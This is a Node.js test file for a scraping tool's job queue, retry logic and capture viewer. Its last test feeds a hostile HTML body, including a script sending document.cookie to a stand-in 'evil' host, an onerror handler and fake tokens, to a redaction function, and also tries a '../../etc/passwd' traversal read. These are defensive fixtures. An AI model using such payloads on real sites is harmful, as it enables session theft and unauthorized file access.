import { test } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, writeFileSync, mkdirSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { openDb, createJob, getJob, statKey, upsertItems, upsertItemStats } from "./db.mjs";
import { progressCounts, pctOf, etaSeconds, backoffSeconds, applyUpdate, requestStop, requestRetry, claimRetry, queueView, listQueue, missingDetail } from "./job-queue.mjs";
import { redactCapture, listCaptures, readCapture } from "./capture-view.mjs";

const fresh = () => openDb(join(mkdtempSync(join(tmpdir(), "jq-")), "t.db"));
const T0 = Date.parse("2026-12-20T10:00:00Z");

test("progress numbers come from the text, the last 'N of M' wins", () => {
  assert.deepEqual(progressCounts("scanned 5 of 20: Blue Moon"), { done: 5, total: 20 });
  assert.deepEqual(progressCounts("cards 1,200 of 3,000 · 5 saved"), { done: 1200, total: 3000 });
  assert.equal(progressCounts("list Claw / Thief"), null);
  assert.equal(progressCounts("7 of 3"), null);
  assert.equal(pctOf(5, 20), 25); assert.equal(pctOf(0, 0), null);
});

test("ETA: seconds per item of the current phase times the items left", () => {
  assert.equal(etaSeconds({ done: 10, total: 30, phaseAt: T0, phaseDone0: 0, now: T0 + 100000 }), 200);
  assert.equal(etaSeconds({ done: 0, total: 30, phaseAt: T0, phaseDone0: 0, now: T0 + 5000 }), null);
  assert.equal(etaSeconds({ done: 30, total: 30, phaseAt: T0, phaseDone0: 0, now: T0 + 5000 }), 0);
  assert.equal(etaSeconds({ done: 4, total: 8, phaseAt: T0, phaseDone0: 3, now: T0 + 10000 }), 40);   // one item since the phase began: 10 s each, 4 left
});

test("queue: progress gives pct and an ETA while running", () => {
  const db = fresh(); const j = createJob(db, { kind: "items-scan", params: { ids: [1, 2, 3, 4] } });
  applyUpdate(db, j.id, { status: "running", progress: "started" }, T0);
  applyUpdate(db, j.id, { progress: "scanned 1 of 4: a" }, T0 + 10000);
  const v = applyUpdate(db, j.id, { progress: "scanned 2 of 4: b" }, T0 + 20000);
  assert.equal(v.status, "running"); assert.equal(v.pct, 50); assert.equal(v.attempts, 1);
  assert.equal(v.eta_s, 20);   // 10 s per item, two left
  const done = applyUpdate(db, j.id, { status: "done", result: { count: 4 } }, T0 + 40000);
  assert.equal(done.status, "done"); assert.equal(done.pct, 100); assert.equal(done.eta_s, null);
  db.close();
});

test("retry: a failed job waits with a growing back-off, then fails for good after 3 tries; fatal errors never retry", () => {
  const db = fresh(); const j = createJob(db, { kind: "equip-db", params: { url: "https://cozy.markets/items" } });
  let t = T0, v;
  for (let n = 1; n <= 3; n++) {
    applyUpdate(db, j.id, { status: "running" }, t);
    v = applyUpdate(db, j.id, { status: "failed", result: { error: "HTTP 500" } }, t + 1000);
    if (n < 3) { assert.equal(v.status, "pending"); assert.equal(v.retry_in_s, backoffSeconds(n)); assert.equal(v.attempts, n); }
    t += 1000 + backoffSeconds(n) * 1000 + 1;
  }
  assert.equal(v.status, "failed"); assert.equal(v.attempts, 3); assert.equal(v.error, "HTTP 500");
  const f = createJob(db, { kind: "nx-history", params: {} });
  applyUpdate(db, f.id, { status: "running" }, T0);
  assert.equal(applyUpdate(db, f.id, { status: "failed", result: { error: "open this job on cozy.markets" } }, T0 + 1).status, "failed");
  db.close();
});

test("retry: a due retry is claimed once, only for its own site, and keeps the checkpoint", () => {
  const db = fresh(); const j = createJob(db, { kind: "equip-db", params: {} });
  applyUpdate(db, j.id, { status: "running", checkpoint: { lists_done: ["Claw/Thief"] } }, T0);
  applyUpdate(db, j.id, { status: "failed", result: { error: "HTTP 503" } }, T0 + 1000);
  const host = () => "cozy.markets";
  assert.equal(claimRetry(db, "cozy.markets", host, T0 + 2000), null, "not due yet");
  assert.equal(claimRetry(db, "meowdb.com", host, T0 + 60000), null, "another site");
  const c = claimRetry(db, "cozy.markets", host, T0 + 60000);
  assert.equal(c.status, "running"); assert.equal(c.attempts, 2); assert.deepEqual(c.state, { lists_done: ["Claw/Thief"] });
  assert.equal(claimRetry(db, "cozy.markets", host, T0 + 60000), null, "claimed once");
  db.close();
});

test("stop: pending stops at once; running is asked and ends as stopped with its data kept; a late report cannot revive it", () => {
  const db = fresh();
  const a = createJob(db, { kind: "items-scan", params: {} });
  assert.equal(requestStop(db, a.id, T0).status, "stopped");
  const b = createJob(db, { kind: "items-scan", params: {} });
  applyUpdate(db, b.id, { status: "running" }, T0);
  const s = requestStop(db, b.id, T0 + 1000);
  assert.equal(s.status, "running"); assert.equal(s.stop_requested, true);
  assert.equal(applyUpdate(db, b.id, { progress: "scanned 3 of 9" }, T0 + 2000).stop_requested, true);   // the extension sees it in the answer
  assert.equal(applyUpdate(db, b.id, { status: "done", result: { stopped: true } }, T0 + 3000).status, "stopped");
  assert.equal(applyUpdate(db, b.id, { status: "running" }, T0 + 4000).status, "stopped");
  // a failure after a stop is not retried
  const c = createJob(db, { kind: "items-scan", params: {} });
  applyUpdate(db, c.id, { status: "running" }, T0); requestStop(db, c.id, T0 + 1);
  assert.equal(applyUpdate(db, c.id, { status: "failed", result: { error: "x" } }, T0 + 2).status, "stopped");
  db.close();
});

test("manual retry: failed or stopped goes back to pending with fresh tries; done jobs are left alone", () => {
  const db = fresh(); const j = createJob(db, { kind: "equip-db", params: {} });
  applyUpdate(db, j.id, { status: "running" }, T0); requestStop(db, j.id, T0 + 1); applyUpdate(db, j.id, { status: "done" }, T0 + 2);
  const r = requestRetry(db, j.id, T0 + 5000);
  assert.equal(r.status, "pending"); assert.equal(r.attempts, 0); assert.equal(r.stop_requested, false); assert.equal(r.finished_at, null);
  const d = createJob(db, { kind: "equip-db", params: {} }); applyUpdate(db, d.id, { status: "running" }, T0); applyUpdate(db, d.id, { status: "done" }, T0 + 1);
  assert.equal(requestRetry(db, d.id).status, "done");
  assert.equal(listQueue(db, { now: T0 }).length, 2);
  assert.equal(queueView(db, "ffffffffff"), null);
  db.close();
});

test("only_missing: items without cozy.markets stats are listed, those with them are not", () => {
  const db = fresh();
  upsertItems(db, [{ id: 11, name: "Alpha Claw" }, { id: 12, name: "Beta Claw" }]);
  upsertItemStats(db, { name: "Alpha Claw", source: "cozy.markets", status: "site data", stats: { req_level: 10 }, itemId: 11 });
  assert.deepEqual(missingDetail(db, [11, 12, 999], statKey), [12, 999]);
  db.close();
});

test("captures: a hostile body is shown with no script, handler, cookie or token", () => {
  const bad = `<html><script>fetch('//evil/'+document.cookie)</script><img src=x onerror="steal()"><a href="javascript:alert(1)">x</a> Set-Cookie: sid=abc123; Authorization: Bearer sk-live-1 GET /x?token=SECRET1&a=1 "api_key":"K-99" eyJhbGciOiJIUzI1.eyJzdWIiOiIxMjM0NTY3.abcdefghij`;
  const out = redactCapture(bad);
  for (const leak of ["fetch(", "onerror", "steal()", "javascript:alert", "abc123", "sk-live-1", "SECRET1", "K-99", "eyJhbGciOiJIUzI1"]) assert.ok(!out.includes(leak), leak + " leaked: " + out);
  const dir = join(mkdtempSync(join(tmpdir(), "cap-")), "q"); mkdirSync(dir);
  writeFileSync(join(dir, "2026-12-20T10-00-00-000Z-_api_x.json"), JSON.stringify({ path: "/api/x", error: "bad shape", from: "", at: "2026-12-20T10:00:00Z", size: bad.length, body_head: bad }));
  const l = listCaptures(dir); assert.equal(l.length, 1); assert.equal(l[0].path, "/api/x"); assert.equal(l[0].error, "bad shape");
  const c = readCapture(dir, l[0].name); assert.ok(c && !c.text.includes("<script"));
  assert.equal(readCapture(dir, "../../etc/passwd"), null); assert.equal(readCapture(dir, "nope.json"), null);
});
